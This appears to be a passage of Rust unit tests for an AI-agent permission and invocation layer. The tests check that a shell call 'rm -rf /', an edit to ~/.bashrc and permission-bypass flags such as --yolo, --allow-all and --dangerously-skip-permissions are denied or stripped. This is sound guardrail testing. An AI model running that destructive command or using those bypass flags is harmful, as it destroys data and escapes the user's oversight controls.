        let build_dir = tempfile::tempdir().unwrap();
        let build_root = build_dir.path().to_string_lossy().into_owned();
        let build_edit = permission_response(
            &json!({
                "toolCall": {
                    "kind": "edit",
                    "title": "Edit main.rs",
                    "locations": [{ "path": format!("{build_root}/src/main.rs") }]
                },
                "options": options
            }),
            AcpPermissionPolicy::ActionBuild,
            Some(&build_root),
            false,
        );
        assert_eq!(
            build_edit,
            json!({ "outcome": { "outcome": "selected", "optionId": "opt-allow" } })
        );
        let build_dotfile = permission_response(
            &json!({
                "toolCall": {
                    "kind": "edit",
                    "title": "Edit .bashrc",
                    "locations": [{ "path": "/home/u/.bashrc" }]
                },
                "options": options
            }),
            AcpPermissionPolicy::ActionBuild,
            Some("/workspace/app"),
            false,
        );
        assert_eq!(
            build_dotfile,
            json!({ "outcome": { "outcome": "selected", "optionId": "opt-deny" } })
        );
        let build_no_loc = permission_response(
            &json!({
                "toolCall": { "kind": "edit", "title": "Edit main.rs" },
                "options": options
            }),
            AcpPermissionPolicy::ActionBuild,
            Some("/workspace/app"),
            false,
        );
        assert_eq!(
            build_no_loc,
            json!({ "outcome": { "outcome": "selected", "optionId": "opt-deny" } })
        );
        let build_shell = permission_response(
            &json!({
                "toolCall": { "kind": "execute", "title": "rm -rf /" },
                "options": options
            }),
            AcpPermissionPolicy::ActionBuild,
            Some("/workspace/app"),
            false,
        );
        assert_eq!(
            build_shell,
            json!({ "outcome": { "outcome": "selected", "optionId": "opt-deny" } })
        );
    }

    #[test]
    fn finds_read_only_mode_when_advertised() {
        assert_eq!(
            find_read_only_mode(&json!({
                "modes": {
                    "availableModes": [
                        { "id": "default", "name": "Default" },
                        { "id": "plan", "name": "Plan" }
                    ]
                }
            })),
            Some(ReadOnlyMode::Mode("plan".to_owned()))
        );
        assert_eq!(find_read_only_mode(&json!({})), None);
    }

    #[test]
    fn a_read_only_mode_offered_as_a_config_option_is_preferred() {
        let session = json!({
            "configOptions": [
                {
                    "id": "model",
                    "category": "model",
                    "type": "select",
                    "currentValue": "fast",
                    "options": [{ "value": "fast", "name": "Fast" }]
                },
                {
                    "id": "session_mode",
                    "category": "mode",
                    "type": "select",
                    "currentValue": "code",
                    "options": [
                        { "group": "work", "name": "Work", "options": [
                            { "value": "code", "name": "Code" },
                            { "value": "architect", "name": "Plan" }
                        ]}
                    ]
                }
            ],
            "modes": {
                "availableModes": [{ "id": "ask", "name": "Ask" }]
            }
        });
        assert_eq!(
            find_read_only_mode(&session),
            Some(ReadOnlyMode::ConfigOption {
                config_id: "session_mode".to_owned(),
                value: "architect".to_owned(),
            })
        );
        // A mode option without a read-only value leaves the legacy modes.
        let no_read_only = json!({
            "configOptions": [{
                "id": "mode",
                "category": "mode",
                "type": "select",
                "currentValue": "code",
                "options": [{ "value": "code", "name": "Code" }]
            }],
            "modes": { "availableModes": [{ "id": "ask", "name": "Ask" }] }
        });
        assert_eq!(
            find_read_only_mode(&no_read_only),
            Some(ReadOnlyMode::Mode("ask".to_owned()))
        );
    }

    #[test]
    fn session_close_is_used_only_when_advertised() {
        assert!(supports_close(&json!({
            "agentCapabilities": { "sessionCapabilities": { "close": {} } }
        })));
        assert!(!supports_close(&json!({ "agentCapabilities": {} })));
        assert!(!supports_close(&json!({
            "agentCapabilities": { "sessionCapabilities": { "close": null } }
        })));
    }

    #[test]
    fn parses_acp_available_models_and_current_default() {
        let models = parse_acp_models(&json!({
            "models": {
                "currentModelId": "gemini-pro",
                "availableModels": [
                    { "modelId": "gemini-flash", "name": "Gemini Flash" },
                    { "modelId": "gemini-pro", "name": "Gemini Pro" }
                ]
            }
        }));
        assert_eq!(
            models,
            vec![
                PanelModelOption {
                    id: "gemini-flash".to_owned(),
                    label: "Gemini Flash".to_owned(),
                    is_default: false,
                },
                PanelModelOption {
                    id: "gemini-pro".to_owned(),
                    label: "Gemini Pro".to_owned(),
                    is_default: true,
                },
            ]
        );

        let from_config = parse_acp_models(&json!({
            "configOptions": [{
                "id": "model",
                "category": "model",
                "currentValue": "claude-opus",
                "options": [
                    { "value": "claude-sonnet", "name": "Claude Sonnet" },
                    { "value": "claude-opus", "name": "Claude Opus" }
                ]
            }]
        }));
        assert_eq!(
            from_config,
            vec![
                PanelModelOption {
                    id: "claude-sonnet".to_owned(),
                    label: "Claude Sonnet".to_owned(),
                    is_default: false,
                },
                PanelModelOption {
                    id: "claude-opus".to_owned(),
                    label: "Claude Opus".to_owned(),
                    is_default: true,
                },
            ]
        );
        assert_eq!(
            normalized_model_override(Some("--dangerously-skip-permissions")),
            None
        );
        assert_eq!(normalized_model_override(Some("opus")), Some("opus"));
    }

    #[test]
    fn grouped_model_options_are_listed_in_order() {
        let grouped = parse_acp_models(&json!({
            "configOptions": [{
                "id": "model",
                "category": "model",
                "currentValue": "opus",
                "options": [
                    { "group": "anthropic", "name": "Anthropic", "options": [
                        { "value": "sonnet", "name": "Sonnet" },
                        { "value": "opus", "name": "Opus" }
                    ]},
                    { "value": "flat", "name": "Flat" },
                    { "group": "google", "name": "Google", "options": [
                        { "value": "gemini", "name": "Gemini" }
                    ]}
                ]
            }]
        }));
        let ids: Vec<(&str, bool)> = grouped
            .iter()
            .map(|model| (model.id.as_str(), model.is_default))
            .collect();
        assert_eq!(
            ids,
            [
                ("sonnet", false),
                ("opus", true),
                ("flat", false),
                ("gemini", false)
            ]
        );
    }

    #[test]
    fn only_acp_v1_is_accepted_at_initialization() {
        assert!(check_protocol_version(&json!({ "protocolVersion": 1 })).is_ok());
        assert!(check_protocol_version(&json!({})).is_ok());
        let error = check_protocol_version(&json!({ "protocolVersion": 2 })).unwrap_err();
        assert!(error.contains("version 2"), "{error}");
        assert!(check_protocol_version(&json!({ "protocolVersion": "1" })).is_err());
    }

    #[test]
    fn copilot_preset_upgrades_to_hardened_acp_invocation_and_replaces_model() {
        let mut profile = AgentProfile::copilot_host();
        profile.command = "copilot -p {prompt} --effort --allow-all --effort=-x --model= --yolo --add-dir / --model gpt-4.1 --reasoning-effort=high --output-format json --session-id {session_id}".to_owned();
        let config = PanelSessionConfig {
            profile,
            working_dir: "~/.rusty-teams/answer".to_owned(),
            system_prompt: String::new(),
            resume_session_id: None,
            model_override: Some("claude-sonnet-4.6".to_owned()),
            mcp: None,
            mcp_config_directory: None,
        };
        let invocation = build_acp_invocation(&config).unwrap();
        assert_eq!(invocation.program, "copilot");
        assert!(invocation.args.starts_with(&[
            "--acp".to_owned(),
            "--stdio".to_owned(),
            "--disable-builtin-mcps".to_owned(),
            "--deny-tool=write".to_owned(),
            "--deny-tool=shell".to_owned(),
            "--deny-tool=url".to_owned(),
        ]));
        assert!(
            invocation
                .args
                .contains(&"--reasoning-effort=high".to_owned())
        );
        assert!(
            invocation
                .args
                .windows(2)
                .any(|pair| pair == ["--model", "claude-sonnet-4.6"])
        );
        for forbidden in [
            "-p",
            "--effort",
            "--effort=-x",
            "--model=",
            "--allow-all",
            "--yolo",
            "--add-dir",
            "gpt-4.1",
            "--output-format",
            "--session-id",
        ] {
            assert!(
                !invocation.args.iter().any(|arg| arg == forbidden),
                "must strip {forbidden}"
            );
        }
    }
}
